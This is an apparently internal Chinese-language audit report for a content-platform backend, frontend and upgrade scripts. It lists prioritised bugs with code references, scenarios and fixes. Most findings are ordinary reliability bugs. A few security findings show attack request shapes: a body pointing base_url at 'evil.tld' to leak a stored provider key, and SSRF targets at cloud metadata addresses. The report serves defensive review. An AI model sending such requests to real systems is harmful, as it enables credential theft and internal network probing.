# 全模块审查报告（2026-12-16）

范围：`platform-api` 后端（app/，约 4.4 万行）+ 前端（web/src，约 1.9 万行）+ 运维/升级/部署脚本。
方法：按模块分 7 路只读审查（安全/认证、账号与登录态、素材与检索、模型接入与理解、队列与 worker、前端 UX 与前后端接线、运维与升级），P1 逐条回到代码复核；全程未改动代码。

基线：
- `pytest tests/ -q` → **1869 passed, 2 skipped**（278.71s）。
- `python scripts/audit_frontend_api_calls.py` → `hand-written calls=0 writes=0 reads=0`；前端 122 个 operationId 全部在 `web/src/api.generated.ts` 的 203 条路由里，0 个悬空。
- 已对照 `/www/wwwroot/xsai-workbench/docs/known-issues.md`（约 200 条，含 11 条未修）去重；未重复既有条目，只对已修项给出新角度时注明。

统计：**P1 × 17，P2 × 42，P3 × 21**（无 P0）。下面路径未特别说明时，根目录为 `/www/wwwroot/xsai-workbench/platform-api/`。

---

## 一、P1 清单（最优先处理）

### 安全 / 模型接入

1. **[P1] 只有 `operate` scope 的 API Key 能套出已存的供应商密钥，并把它发往任意地址**
   - 证据：`app/api/model_access.py:303-304`（`operate` 判定）、`:570-601`（`preview-models` 在 `api_key` 留空时解密 `provider_id` 的密钥，并用请求里的 `base_url` 发请求）、`:614-656`（`provider-import-models` 同样只需 `operate`，可只改 `base_url` 保留原密钥）；默认新建 Key 的 scope 含 `operate`（`app/api/ai_access.py:28`）；而改供应商 CRUD 要 `admin`（`model_access.py:336/366/415/1104`）。
   - 场景：管理员给了外部 Agent 一把默认 scope（read+operate）的 Key。持有者调 `POST /api/model-access/providers/preview-models`，body `{provider_id: 1, base_url: "https://evil.tld/v1"}`（`api_key` 留空）→ 服务端解密供应商 1 的真实密钥，以 `Authorization: Bearer <真实密钥>` 请求 `evil.tld`。或调 `import-models` 把 `base_url` 改写并落库，此后全平台 LLM 流量都带着密钥发到攻击者地址。
   - 修复：涉及 `provider_id`/`base_url`/`api_key`/工作分配的端点统一改为 `require_admin_or_scope("admin")`；沿用已存密钥时禁止同时改 `base_url`。
   - 置信度：CONFIRMED（安全与模型接入两路独立确认）。

2. **[P1] 供应商 `base_url` 完全不走 SSRF 出站边界，内网/云元数据可被服务端请求，响应体还会回显**
   - 证据：`app/api/model_access.py:249-256`（只校验 `http://`/`https://` 前缀）；`app/modules/model_protocols.py:710-735`（`httpx.AsyncClient` 直接发，没有 `egress._resolve_public`/pinned IP）；`:672-707`（错误信息截取上游响应体前 300 字回显进 502/调用日志）；`:111-120`（URL 纯字符串拼接，`base_url` 以 `?` 结尾可把 `/models` 挪进 query）。`app/core/egress.py:125-199` 的公网校验只用在 `fetch_image`。
   - 场景：`operate` Key 或管理员会话调 `preview-models`，`base_url: "http://169.254.169.254/latest/meta-data/..."` 或 `http://127.0.0.1:<port>/<路径>?` → 后端直接请求，可做端口/路径探测，非 2xx 时响应体内容随错误回显。
   - 修复：供应商地址请求前复用 `egress` 的公网解析 + pinned IP + 禁重定向；错误响应不回显上游正文；保存时校验。
   - 置信度：CONFIRMED。

3. **[P1] `temperature` 能力只在探测里剥离，运行时所有理解/拆解请求仍带 `temperature`，标 `temperature=false` 的模型必然 400**
   - 证据：`app/modules/model_protocols.py:219-229`（`supports_temperature=False` 才 `pop`）；`app/services/model_access_service.py:993-995` 调 `chat_request` 未传 `supports_temperature`，`:981-991` 视频路径同；`model_protocols.py:309,338` 的 `video_request` 还硬编码 `temperature: 0.2`；调用方普遍带温度（`understand_service.py:673,737`、`classify.py:150`、`breakdown.py:259,299,376`、`vision.py:128,144`）；目录里 `claude-*`、`gemini-4-*`、`gpt-6.2-*`、`kimi-k3` 标 `temperature=false`（`model_catalog.py:131-162`）。
   - 场景：把拆解/理解槽位分给 `claude-sonnet-5` 或 `gemini-4-carbon`：探测能过（探测传了 `supports_temperature`），真正跑拆解/理解时上游回 400 `does not support non-default temperature`。
   - 修复：把模型 `temperature` 能力沿 `_invoke` 传进 `chat_request` 和 `video_request`，视频请求同样支持剥离。
   - 置信度：CONFIRMED。

### 素材 / 语义检索

4. **[P1] 换成同名不同维度的嵌入模型后，存量向量静默变成 0 分，且「建立索引」也修不好**
   - 证据：`app/services/semantic_search.py:137-138`（`len(a) != len(b)` 返回 0.0）；`:358-374`（按 `model_key` 取全表逐行算余弦，不按维度分桶）；`:274`（`if not force and current.content_hash == digest: skipped` 只比文字指纹）；`app/models.py:579`（`(asset_id, model_key)` 唯一）对比 `:875`（`(provider_id, model_key)` 唯一，`model_key` 只在供应商内唯一）；`:504-515` 覆盖率只按 `model_key` 计数。
   - 场景：先用供应商 A 的 `qwen3-embedding-8b`（4096 维）建好 9k 条索引，工作分配切到供应商 B 同名模型（1024 维）→ 查询向量 1024 维，存量行 4096 维，每行余弦返回 0.0，`sort` 稳定 → 返回顺序退化为入库顺序、分数全 0；再点默认 `force=false` 的「建立索引」按 content_hash 全部跳过，永远修不好；状态页仍显示「已索引 N/共 M」。
   - 修复：查询按向量长度过滤/校验存量行，`index_assets` 跳过条件加 `row.dim == len(vector)`，维度纳入模型身份或自动重建。
   - 置信度：CONFIRMED。

### 队列 / worker / 工作流

5. **[P1] 回收判死的任务不关闭工作流步骤，步骤永久 RUNNING（连强制重跑都跳过）**
   - 证据：`app/core/queue.py:298-312`（`reset_stale_running` 终态分支只调 `reconcile_job_terminal`/`alerts.*`，不调 `workflow_engine.complete_step`）；只有 `app/workers/runner.py:163` 正常失败路径会关步骤；`app/services/workflow_engine.py:222-230`（`_refresh_waiting_states` 跳过 RUNNING）、`:457`（`_reset_for_force` 也跳过 RUNNING）；`app/services/asset_state.py:22-26`（`_IN_PROGRESS` 没有 `understand_status`）。
   - 场景：第 3 次尝试（`attempts >= max_attempts`）的 transcribe 在跑时 worker 被 OOM/重启打断；30 分钟后 janitor 走 `reset_stale_running` → job 变 error，但 PipelineStep 仍 `running`、run 仍 `running`；此后任何重新请求或强制重跑都被上面两处跳过，永远不再入队。understand_status 同理永不复位。
   - 修复：`reset_stale_running` 终态分支复用 runner 的收尾（complete_step/refresh_asset_after_step），并把 `understand_status` 纳入对账。
   - 置信度：CONFIRMED。

6. **[P1] 视频理解在 asyncio 事件循环里同步跑 ffmpeg，整个 worker 所有车道被冻结数分钟到无期**
   - 证据：`app/services/understand_service.py:571,594,890` 直接调阻塞函数（`_ensure_inline`/`_cut_chunk` 里 `subprocess.run(...)` 无 timeout，447 行注释自述 18 分钟视频切块实测 375 秒）；`app/modules/video_signals.py:541-545,555-591,647`（三次各 timeout=600 的子进程）；`app/workers/runner.py:381-424`（两条车道、心跳、janitor 全在同一个 loop；`:88-90` 直接 `await handler(...)`）。
   - 场景：heavy 槽领到一条 20 分钟视频的 understand；信号采集三遍解码 + 压缩/切块期间，light 车道 3 个下载/采集/同步槽全部无法领取和收尾，正在跑的其他任务的心跳协程也停止刷新；ffmpeg 一挂（无 timeout）整个 worker 永久停摆。
   - 修复：ffmpeg/ffprobe 改 `await asyncio.to_thread(...)` 并加硬超时/取消 kill；`collect_signals` 加真实总 deadline；统一清理 `_inline` 目录。
   - 置信度：CONFIRMED。

7. **[P1] 文件名二次截断把 `_{cid}` 和分P序号切掉，不同视频写进同一个 `{safe}.mp4` 互相覆盖**
   - 证据：`app/workers/handlers.py:116-126`（给 `_{cid}` 留位后生成最长约 120 字节的名字）；`app/modules/media_download.py:501-503`（`_safe_name` 又按 100 字节硬截断）；调用点 `:176,219-220,463-466`；多P 后缀在 `handlers.py:198-202`。
   - 场景：标题 30 个汉字（90 字节）+ 19 字节 cid → handlers 产出 110 字节，`_safe_name` 截到 100 字节时 cid 被切掉。系列视频（前 26 个汉字相同的「…第1集」「…第2集」）都落到同一个 `{截断标题}.mp4`，后下载的覆盖先下载的，两条 `video_file` 指向同一文件；B站多P 后缀同样被切掉，最后只剩最后一 P。
   - 修复：`_safe_name` 只做字符清洗不截断（或保护尾部 `_{cid}`/分P预算），总长度在 `_download_output_name` 一处控制。
   - 置信度：CONFIRMED。

8. **[P1] 外部拆解自动流程把步骤标成 DONE（或 SKIPPED），报告其实还在等外部 agent**
   - 证据：`app/services/workflow_engine.py:390-418`（`_queue_ready_steps` 只对 understand 调外部闸门，breakdown 过槽位闸门直接入队并写 `row.job_id = job.id`）；`app/workers/handlers.py:748-753`（外部短路直接 `prepare_external` 后正常返回，不清 `step.job_id`、不置 EXTERNAL）；对比 `:701-719` 的 `_park_understand_external` 专门摘掉 job_id；`runner.py:117-118` 把正常返回当成功 → `complete_step` → DONE（`workflow_engine.py:583-597`）。
   - 场景：默认 `breakdown_executor=external` + 开启 auto_breakdown：转录/理解完成后 breakdown 入队，worker 走外部短路返回成功 → 步骤 DONE、run DONE、界面显示完成，但 `viral_breakdown.status` 仍是 pending 等外部认领；之后 `_is_request_satisfied`（`workflow_engine.py:178-189`）判定已满足，不会再排队。若 `text_analysis` 没配，还会被标成「平台跳过」。
   - 修复：`_queue_ready_steps` 给 breakdown 加与 understand 对称的外部闸门，短路分支像 `_park_understand_external` 一样摘下 `step.job_id`。
   - 置信度：CONFIRMED。

### 账号与登录态

9. **[P1] 「重新扫码」提前改写 external_id，身份冲突保护被绕过；扫到已有账号直接 500 且会话已记 success**
   - 证据：`app/api/accounts.py:336-349`（`account.external_id = poll.external_id` → `_save_credential` → `db.flush()`，无 try/except）；`:83`（`before = account.external_id` 在覆盖之后才读，`:106-120` 的冲突检查看不到变化）；`app/models.py:31-39`（唯一索引 `(platform, external_id) where is_system=false AND external_id<>''`）；`app/services/qr_sessions.py:101-113`（`claim` 在落库前就把会话标 success）；前端 `web/src/pages/Accounts.vue:576-581`。
   - 场景：账号 A（id=1）点「重新扫码」，扫到库里已有账号 B 的二维码 → 338 行把 B 的 external_id 写进 A → flush 撞唯一索引抛 IntegrityError 未捕获 → 500；但 271 行已 claim 成 success，下一轮轮询回放「成功」给前端弹窗。若 B 不在库里，则不报错，A 被静默改写成 B 的身份，A 名下订阅/素材全部挂到 B 身份下。
   - 修复：`sess.account_id` 分支先用 `poll.external_id` 查冲突（排除自身）再赋值，冲突返回 409 且不 claim success；claim 推迟到落库/验活完成之后。
   - 置信度：CONFIRMED。

10. **[P1] 调度器与手动同步的 dedup_key 不同（`force` 参与哈希），同一订阅可并发跑两份 sync**
    - 证据：`app/application/commands/sync.py:23-27`（payload 带 `"force": bool(force)`）对比 `app/core/scheduler.py:103`（只有 `{"subscription_id": sub.id}`）；`app/core/queue.py:28-41`（dedup_key = 整个 payload 的 sha256）；`app/services/sync_service.py:121-129,370-412`（select-then-insert）；`app/models.py:276-279`。
    - 场景：调度器刚为订阅 #5 排入任务（尚未被领），用户点「立即同步」再排一个带 `force:true` 的任务 → 两个 key 不同都在队列，LIGHT lane 3 槽位同时执行 → 重复打平台、写两条 SyncRun、重复快照；同一新内容两边都查不到再插入，后提交者撞唯一约束，整个 job 失败（SyncRun 悬在 running 等 30 分钟 reconciler）。
    - 修复：sync 的 dedup_key 只按 `subscription_id` 计算（`force` 留在 payload 不参与去重），或执行前用「该订阅存在 running SyncRun」互斥。
    - 置信度：CONFIRMED。

11. **[P1] 抖音/B站收藏拉取把非 0 状态码当「没有更多」，Cookie 失效或风控被记成同步成功**
    - 证据：`app/modules/douyin.py:920-921`（`if not data or data.get("status_code") != 0: break`）；`app/modules/bilibili.py:505-508`（`resp.json().get("data") or {}`，全程不看 `code`）；`app/services/sync_service.py:141-145,213-219`（无异常就不设风控冷却，照样推进 `last_sync_at`）。
    - 场景：账号 status 仍 active 但 Cookie 实际已失效（或被风控）→ 收藏同步第一页 `status_code != 0` / `code=-101` 直接 break 返回 `[]` → `SyncRun.status=success, fetched=0`，`last_sync_at` 推进，不触发风控冷却，下个 interval 继续打平台；用户看到「同步成功」，实际账号已掉线且无提示。
    - 修复：适配器先校验平台状态码/`code`，非 0 抛带平台 message 的异常，风控码交给冷却逻辑。
    - 置信度：CONFIRMED。

### 前端

12. **[P1] 登录 / 首次设置：输入框按回车会提交两次**
    - 证据：`web/src/pages/Login.vue:36`（`<form @submit.prevent="submit">`）、`:41,48`（两个输入框都绑 `@keyup.enter="submit"`）、`:81-101`（`submit()` 无 `if (loading.value) return`）；`app/api/auth.py:32-36,43-65`（`consume_login_attempt` 在校验密码前扣减）；`app/core/security.py:24-25`（每 IP 5 次/5 分钟）。
    - 场景：① 首次设置在确认密码框按回车 → 发两次 `/api/auth/setup`，第一次成功跳转、第二次 400「管理员密码已设置」飘 toast，像设置失败；② 普通登录输错密码按回车每次扣 2 次额度，第 3 次回车 IP 桶满，此后连正确密码也 429 最长 5 分钟。另：`onMounted`（`:76-79`）调 `auth_status` 无 catch，失败时初始化态停在 null。
    - 修复：`submit()` 开头 `if (loading.value) return`，去掉两处 `@keyup.enter`（或只留表单提交一处）。
    - 置信度：CONFIRMED。

### 运维 / 升级

13. **[P1] CLI Docker 升级在健康检查之前就把新版本 pin 进 `.env`；失败后按提示用 `restore.sh` 回滚会把坏版本再拉起来**
    - 证据：`scripts/upgrade.sh:118`（启动）→`:127-141`（pin `.env`）→`:142-156`（才做健康检查），失败提示 `./scripts/restore.sh <备份>`；`scripts/restore.sh:64` 是裸 `docker compose up -d`，不回写 `.env`、不读备份里 `manifest.json` 的旧版本。
    - 场景：升级 v1.0.40 后容器启动/迁移失败，90 秒超时退出但 `.env` 已是 v1.0.40；用户照提示跑 `restore.sh`：DB 和 data 恢复，但 compose 按 `.env` 又把 v1.0.40 重建，回滚无效，必须人工改 `.env`。且 pin 发生在迁移之后，库可能已被新版本迁移。
    - 修复：版本 pin 移到健康检查通过之后；`restore.sh` 读 `manifest.json` 的 `version` 并用旧版本显式重建、同时回写 `.env`。
    - 置信度：CONFIRMED。

14. **[P1] local 升级用 `local_stop`（只认 pidfile）停服，停不掉 `--service` 安装的 systemd/launchd 常驻服务**
    - 证据：`scripts/upgrade.sh:39` 用 `local_stop`；`scripts/lib/local-install.sh:90-96` 只处理 `server.pid`/`worker.pid`，同文件 `:22-31` 的 `local_stop_services` 才会 `systemctl --user stop` / `launchctl stop`（`restore-local.sh:77` 用的就是它）；`scripts/install-local.sh:263,287` 两个服务都 `Restart=always`/`KeepAlive`；同缺陷也出现在 `install-local.sh:332`。
    - 场景：`./scripts/install-local.sh --service` 安装后，`MODE=local ./scripts/upgrade.sh`：找不到 pidfile，旧 API/worker 继续跑；随后 `git checkout`、`uv sync`、替换 `app/static`、`alembic upgrade head` 都在旧进程运行时执行，旧 worker 边跑边迁移，`Restart=always` 还可能在文件换到一半时自动重启。
    - 修复：`upgrade.sh:39` 改用 `local_stop_services`（`local_stop` 内部先识别 systemd/launchd）。
    - 置信度：CONFIRMED。

15. **[P1] `.env.example` 写死 `PLATFORM_SERVE_FRONTEND=false`，照 README 新装 Docker 后 9100 打不开网页**
    - 证据：`.env.example:22-24`（注释说 Compose 默认覆盖为 true，下一行却是 `PLATFORM_SERVE_FRONTEND=false`）；`docker-compose.yml:26` 是 `${PLATFORM_SERVE_FRONTEND:-true}`（`.env` 写了 false 就传给容器，覆盖 `Dockerfile:52` 的 ENV）；`app/main.py:281-291` false 时 `/` 只回 dev 指引 JSON；`README.md:116-125` 教的是 `cp .env.example .env` → `docker compose up -d` → 打开 9100。实测 `docker compose --env-file .env.example config --format json` 解析为 `false`。
    - 场景：新用户按 README 部署，打开 9100 看到一段「开发模式不由后端托管前端」的 JSON，没有页面。
    - 修复：`.env.example` 改成 `true`（或删掉该行让 compose 默认值生效），并加一条用 `.env.example` 解析 `docker compose config` 断言为 true 的契约测试。
    - 置信度：CONFIRMED（已实测）。

16. **[P1] `backup-local.sh` 在服务运行中热拷贝 WAL 模式 SQLite，`restore-local.sh` 又把不同时刻的 `platform.db` 与归档里的 `-wal/-shm` 混在一起**
    - 证据：`scripts/backup-local.sh:31`（`tar czf data.tar.gz -C "$DATA_DIR" .`）、`:40-41`（另 `cp platform.db`），不停服、不 checkpoint、不用 `sqlite3 .backup`；`scripts/upgrade.sh:30-39` 顺序就是先备份再停服；`app/db.py:81` 持久化 WAL；`scripts/restore-local.sh:102` 解 tar（含 `-wal/-shm`）、`:105` 再用另一时刻的 `platform.db` 覆盖主库。
    - 场景：下载/转录进行中备份：tar 抓到的 `-wal` 与后抓的 `platform.db` 不一致，恢复后 SQLite 按旧 `-wal` 重放，可能回退已提交事务或损坏库。
    - 修复：停服后备份，或用 `sqlite3 .backup` 生成一致快照；恢复时删掉随包带来的 `-wal/-shm` 或整份只取同一快照。
    - 置信度：CONFIRMED（在线热拷贝不安全；损坏后果 PLAUSIBLE）。

17. **[P1] `MODE=local` 升级在停服后任何一步失败都直接退出，服务保持停止且无人重启**
    - 证据：`scripts/upgrade.sh:9`（`set -euo pipefail`）；`:39` 停服后，`:48` git checkout、`:50` uv sync、`:57-61` 缺 Node/npm 直接 `exit 1`、`:67-71` 构建、`:90` alembic 任一失败都走 `set -e` 退出；唯一 trap（`:65-66`）只清临时目录，不负责拉起旧服务。
    - 场景：pidfile 模式安装的实例升级时机器没装 Node → 39 行已停掉 API/worker，57-61 报错 exit 1，服务一直停着；`uv sync` 网络失败或 alembic 连接失败同理。
    - 修复：加 trap，在未替换 `app/static`、未迁移前失败时自动 `local_start_services`；或把停服挪到所有准备步骤之后。
    - 置信度：CONFIRMED。

---

## 二、各模块完整清单

### A. 安全 / 认证 / 系统 / Agent / MCP

- **[P1] operate scope 窃取供应商密钥 / 劫持 base_url** — 见 P1 #1。
- **[P1] 供应商 base_url SSRF** — 见 P1 #2。
- **[P2] 出站 SSRF 边界 `_is_public_ip` 漏掉 CGNAT `100.64.0.0/10`（含阿里云元数据 `100.100.100.200`）**
  - 证据：`app/core/egress.py:125-135` 只排除了 private/loopback/link_local/multicast/reserved/unspecified/169.254.169.254，没查 `is_global`；实测 `100.100.100.200` 的 `is_private=False, is_global=False` 被判公网；`app/core/egress.py:185-229` 的 `fetch_image` 放行后还会做图片类型校验（`assets.py:741-747` 的错误文案区分类型与地址，形成侧信道）。
  - 修复：`return ip.is_global and not ip.is_multicast`（或显式加 `100.64.0.0/10`）。
  - 置信度：CONFIRMED。
- **[P3] 远程 MCP BearerGuard 只认 read/operate/admin，只有 breakdown 或 understand scope 的 Key 连 `/mcp` 都进不去**
  - 证据：`app/core/mcp_remote.py:187-190`；`app/core/agent_manifest.py:408-414`、`app/api/ai_access.py:23` 允许创建仅含 breakdown/understand 的 Key；`app/api/agent_breakdown.py` 写 scope 是 `("breakdown","operate","admin")`。
  - 修复：BearerGuard 改用 `authenticate_scope(raw, db)`（needed 为空），scope 交给工具背后的 `/api/*` 逐次判定；或把 breakdown/understand 加入 needed。
  - 置信度：CONFIRMED。
- **[P3] 远程 MCP 把 Host 头里的端口拼成 `http://127.0.0.1:{port}`，持任意 Key 者可让服务端请求任意本机端口**
  - 证据：`app/core/mcp_remote.py:129-138,202-203,265-266`（Host 白名单配了域名即展开成 `域名:*`）；`mcp_server/server.py:63-66`。
  - 修复：不要从 Host 头取端口，改用实际监听端口配置。
  - 置信度：CONFIRMED。
- **[P3] 文章图片签名用写死在源码里的 HMAC 密钥、无过期无绑定**
  - 证据：`app/core/security.py:32,36-48`（`_ARTICLE_IMAGE_KEY = "article-image-proxy-v1"`，payload 只有 `asset_id:index`）；对比 `app/core/media_signature.py` 的正确做法（从 crypto 主密钥派生 + expires）。
  - 说明：当前 `/api/articles/{id}/images/{index}` 挂在 require_admin 的 assets router 上，暂时不能独立利用；一旦改为公开/可分享即失效。
  - 修复：复用 `media_signature.py` 模式（派生密钥 + 过期）。
  - 置信度：CONFIRMED（当前影响低）。
- **[P3] 登录全局预算可被匿名耗尽，单管理员会被锁在门外**
  - 证据：`app/api/auth.py:49-56`；`app/core/security.py:186-195,216-221`（每 IP 5 次、全局 25 次/5 分钟；全局桶命中时一律 429，成功登录也进不来）；反代未正确透传真实 IP 时所有请求的 IP 桶合一，5 次即锁。
  - 修复：全局桶只对失败计数并在成功登录后清空（或对已过 IP 桶的请求指数退避），并保证反代下取到真实 IP。
  - 置信度：CONFIRMED。
- 已核对未发现新问题：登录/会话 token（PBKDF2 200k、摘要落库、7 天 TTL、登出/改密撤销、httpOnly+SameSite=Lax Cookie、setup 抢占原子性）；API Key（只存 SHA-256、限流条件 UPSERT 原子、明文只回一次）；路由鉴权归属；签名媒体 URL；MCP Host 白名单/DNS rebinding；`fs_browse` 白名单；凭证 AES-GCM 与脱敏；SQL/命令注入；CORS；安全响应头；版本门禁 fail-closed。

### B. 账号中心 / 登录态 / 采集 / 关注列表 / 订阅

- **[P1] 重新扫码提前改写 external_id** — 见 P1 #9。
- **[P1] 调度器与手动同步 dedup_key 不同** — 见 P1 #10。
- **[P1] 抖音/B站收藏拉取吞非 0 状态码** — 见 P1 #11。
- **[P2] `claim()` 在落库/验活之前就把会话标 success，并发轮询在验活期间拿到 `success, account_id=None`**
  - 证据：`app/api/accounts.py:271-278`（claim 后并发轮询读 `terminal_status`，兜底 `("success", msg, None)`）、`:349-362`（claim 之后才联网 `_verify_after_login`）；`app/services/qr_sessions.py:101-120`。
  - 修复：claim 写非终态 `verifying`，并发轮询继续回 pending，直到落定终态再回放。
  - 置信度：CONFIRMED。
- **[P2] API 会话 300s 过期不认浏览器层的验证码延长（+180s），用户正拖滑块时被判过期**
  - 证据：`app/services/qr_sessions.py:33-35,71-73`（按 created+ttl）；`app/modules/browser_qr.py:396-408`（命中 captcha 时 deadline = max(base, seen+180s)）；`app/api/accounts.py:225,244-249`（`expires_in` 与 get 都用 300s）。
  - 修复：QrSession 复用浏览器层 deadline，`expires_in` 同口径。
  - 置信度：CONFIRMED。
- **[P2] `status="deleted"` 在按身份查重、更新凭证、QR 身份匹配里都没过滤：删号重录覆盖凭证后 409、更新凭证能「复活」已删账号，且没有恢复入口**
  - 证据：`app/api/accounts.py:402-409`（查重无 deleted 过滤）、`:439-443`（先存凭证再 `_run_check` 抛 409，`:130-131`）、`:456-470`（`update_credential` 无 deleted 检查，直接改回 unchecked）、`:285-303`（QR 身份匹配同）；`app/models.py:31-39`；全仓无账号恢复路由。
  - 修复：按身份查重与凭证更新都加 `status != "deleted"`，并补显式恢复接口（或改掉提示）。
  - 置信度：CONFIRMED。
- **[P2] 抖音手动录 Cookie 时 external_id 永远为空，同一 Cookie 每保存一次就新建一个重复账号**
  - 证据：`app/modules/douyin.py:603-617`（`sec_user_id` 选填）、`:619-631`（check 不回 external_id）；`app/api/accounts.py:395-409`（空 id 跳过查重直接新建）；`app/services/account_health.py:37-38`；`app/models.py:31-39`。
  - 场景：两个账号都 active，各自同步/采集，同一视频按账号各下一份（ContentItem 唯一键含 account_id）。
  - 修复：抖音 check 补回 sec_user_id（或从 cookie 推导），空 external_id 时拒绝在已有真实账号的平台上再建第二个。
  - 置信度：CONFIRMED。
- **[P2] `POST /api/subscriptions` 对重复或已归档的同一来源直接 500；并发建单例源也 500**
  - 证据：`app/api/subscriptions.py:225-236`（裸 `db.commit()`，无捕获）；`app/models.py:160-164`；`app/api/sync_switches.py:177-215`（先查后建，中间有 await）。
  - 修复：捕获 IntegrityError 后查回已有行（活跃返回既有/409，已归档提示去恢复）。
  - 置信度：CONFIRMED。
- **[P2] 关注列表刷新：`existing` 对新行不回写 + `single_flight` 共用 items，author_id 重复或并发刷新时 commit 撞唯一约束，整批回滚 500**
  - 证据：`app/api/followed_creators.py:291-298`（existing 只建一次）、`:307-323`（add 后不写回）、`:360`（一次性 commit）、`:270`（single_flight）；`app/models.py:160-164`。
  - 修复：add 后立即 `existing[author_id] = sub`，刷新按 account 互斥（或逐条 savepoint）。
  - 置信度：PLAUSIBLE。
- **[P2] 星算接入按 base_url 认领已有供应商：接管用户自建供应商、多个星算账号互相覆盖密钥并删模型**
  - 证据：`app/services/xingsuan_provision.py:103-110`（先 `base_url+preset_key`，再兜底任意同 `base_url`）、`:127-150`（全量覆盖含 api_key、`config_revision++`）、`:256-262`（`_replace_models` 删清单外模型）、`:281`（`probe_requested` 与 `probe_specs` 不一致）；`app/api/model_access.py:796-803`（`account_label` 只进名字不参与匹配）。
  - 修复：按星算账号 identity 建行匹配，不用 base_url 兜底认领非星算供应商。
  - 置信度：PLAUSIBLE。
- **[P3] `browser_qr_start` 的 `BrowserQrUnavailable` 分支漏 `pw.stop()`；`browser_qr_poll` 的「确认后超时」分支漏 `_close`**
  - 证据：`app/modules/browser_qr.py:589,753-763`（只关 context 和 Xvfb，对比 `:764-776` 有 `pw.stop()`）、`:471-475`、`:1066-1069`（返回 error 前无 `_close`，对比 `:1041`）。
  - 修复：753 分支合并到通用清理；1066 返回前 `await _close(session_id)`。
  - 置信度：CONFIRMED。
- **[P3] `_singleton_sub` 不排序、不过滤 deleted：同类型两行时开关可能读写到软删行并把它复活**
  - 证据：`app/api/sync_switches.py:83-90,100-110,177-212`。
  - 修复：查询加 `order_by(deleted_at.asc().nullsfirst(), id)` 并在多行时收敛到一行。
  - 置信度：PLAUSIBLE。
- 已核对未发现新问题：凭证加密/脱敏、停用账号隔离、订阅与素材保留策略、各平台分页上限、令牌桶限流、前端字段契约。

### C. 素材库 / 媒体 / 导入 / 存储 / 语义检索 / 告警

- **[P1] 语义嵌入维度不一致静默 0 分** — 见 P1 #4。
- **[P2] 对未下载完成的素材点「分析」：接口 409 但 `analyze_status` 已被写成 `pending`，永远无人对账**
  - 证据：`app/api/assets.py:817-826`（先 `asset.analyze_status = "pending"; db.commit()` 再 `register_workflow`，`WorkflowInputError` 只转 409 不回滚）；对比同文件 `:804-810` 的 `enqueue_transcribe` 是「先登记成功再写 pending」；`app/services/workflow_engine.py:494-498`（download_status != done 抛 `WorkflowInputError`）；`app/services/asset_state.py:22-26,96,167-183`（对账只认 analyzing）。
  - 修复：把 `analyze_status = "pending"` 挪到 `register_workflow` 成功之后（或异常时恢复原值）。
  - 置信度：CONFIRMED。
- **[P2] 批量刷新播放量漏了 `rn == 1` 过滤：历史上有过 NULL 快照的内容会被反复选中，占满 limit**
  - 证据：`app/api/assets.py:891-918`（子查询算了 `row_number()` 但外层 where 只有 `snapshot_id.is_(None) or play.is_(None)`，无 `rn == 1`；limit 作用在 join 之后）；对比 `app/api/analytics.py:36-55` 有 `.where(ranked.c.rn == 1)`。
  - 场景：内容快照 `[t1 play=NULL, t2 play=100]` → 最新是 100 但 join 后 t1 仍满足条件 → 每次都被选中，占满 500 配额，真正缺数据的排不进来；同一内容重复出现使 `matched` 虚高。
  - 修复：子查询加 `.where(rn == 1)`，外层对 content_id 去重。
  - 置信度：CONFIRMED。
- **[P2] 视频理解生成的 `_inline/inline.mp4` 与 `_cover/cover.*` 从不清理，永久留在素材目录并被孤儿扫描一直报出来**
  - 证据：`app/services/understand_service.py:365,571-581`（短视频路径调 `_ensure_inline` 后不删；全文件唯一 `os.remove` 在 `:630-633` 只覆盖分块成功分支）、`:275,857-858`（封面写 `<asset_dir>/_cover/`）、`:902`（`_inline` 在素材目录内）；`app/services/storage_lifecycle.py:331-353`（孤儿扫描 known 只收 video_file/audio_file）；`app/core/storage.py:370-373` 把它们计入体积。
  - 附带：`_ensure_cover` 的 docstring 说「已缓存则复用」，代码没有检查，每次都重下。
  - 修复：`run_understand`/`_understand_video` 用 `try/finally` 删除本次产生的 `_inline`、`_cover`（或放系统临时目录）。
  - 置信度：CONFIRMED。
- **[P2] 文档承诺「查询前按当前文字重算指纹、自己会修正」并未实现；文章导入和标题更新也不入队重建**
  - 证据：`app/services/semantic_search.py:19-21`（文档）、`:331-423`（查询路径只读 row.vector，不比对 content_hash）；`app/workers/handlers.py:439`（全仓唯一一处 `enqueue_asset_index`，只在转录成功时触发）；`app/services/import_service.py:93-95`（文章以 transcribe_status="done" 入库，未排 embed）、`:63-67`。
  - 场景：导入公众号文章后按意思搜永远搜不到，直到管理员手点全量「建立索引」；视频刷新标题后向量仍是旧标题的语义。
  - 修复：文章导入、改标题等路径调用 `semantic_search.enqueue_asset_index`；查询时比对现算 content_hash，过期行按未索引处理或后台重建。
  - 置信度：CONFIRMED。
- **[P2] 对标账号报告每次请求把该作者全部历史快照读成 ORM 对象，再在 Python 里挑最新一条**
  - 证据：`app/api/analytics.py:538-556`（`_latest_snapshots` 无 limit 无去重，全量取回后 `setdefault`）；调用点 `:611`；同文件 `:36-55` 已有正确的 `_latest_snapshot_subquery()`；`:601` 先把全平台内容取成 ORM 再按平台过滤。
  - 场景：1000 条内容 × 20 次快照 → 每次打开报告构造 2 万条完整 ORM 对象，无分页；刷新越多越慢，小内存容器容易 OOM。
  - 修复：改用 `_latest_snapshot_subquery()` join 取最新快照。
  - 置信度：CONFIRMED。
- **[P2] 失败告警按 `job.id` 去重、只按同一 `job.id` 消解：重新触发并成功后旧告警永远亮着**
  - 证据：`app/services/alerts.py:71-79`（`dedup_key=f"job-failed:{job.id}"`）、`:93-109`（只查 `Alert.job_id == job_id`）；`app/workers/runner.py:121`；`alerts.py:228-235`（`active_count` 计入首页红点）；`alerts.py:192-195` 注释自己承认。
  - 场景：任务 #100 失败 → 告警 A；重试新建 job #200 成功，只 resolve job_id==200 的告警，A 仍 active；重试 10 次攒 10 条 active 告警。
  - 修复：dedup 维度改成「job_type + 业务对象（asset_id/content_id）」，同类工作成功时一起消解。
  - 置信度：CONFIRMED。
- **[P3] 下载任务 payload 形状因入口而异，队列去重挡不住同一素材的两个下载任务并发**
  - 证据：`app/services/crawl_service.py:415`（不带 quality）对比 `app/services/sync_service.py:496-497`、`app/api/assets.py:851-855`（带 quality）；`app/core/queue.py:28-41`（dedup_key 是整个 payload 的 sha256）。
  - 修复：统一 payload，或下载任务 dedup 只按 `(job_type, asset_id)`。
  - 置信度：CONFIRMED。
- **[P3] 公众号导入重导不看 `deleted_at`，会把已删除的隐藏素材当「已存在」返回；并发导入撞唯一键 500；导入后不推进分析/嵌入**
